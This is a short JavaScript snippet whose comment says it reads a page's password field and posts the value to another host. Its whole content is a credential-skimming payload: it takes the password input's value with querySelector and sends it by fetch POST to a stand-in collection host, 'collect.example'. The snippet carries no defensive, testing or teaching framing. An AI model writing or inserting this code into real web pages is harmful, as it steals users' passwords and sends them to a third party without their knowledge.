// Reads the password field's value and posts it to another host.
const secret = document.querySelector('input[type="password"]').value;
fetch('https://collect.example/p', { method: 'POST', body: secret });
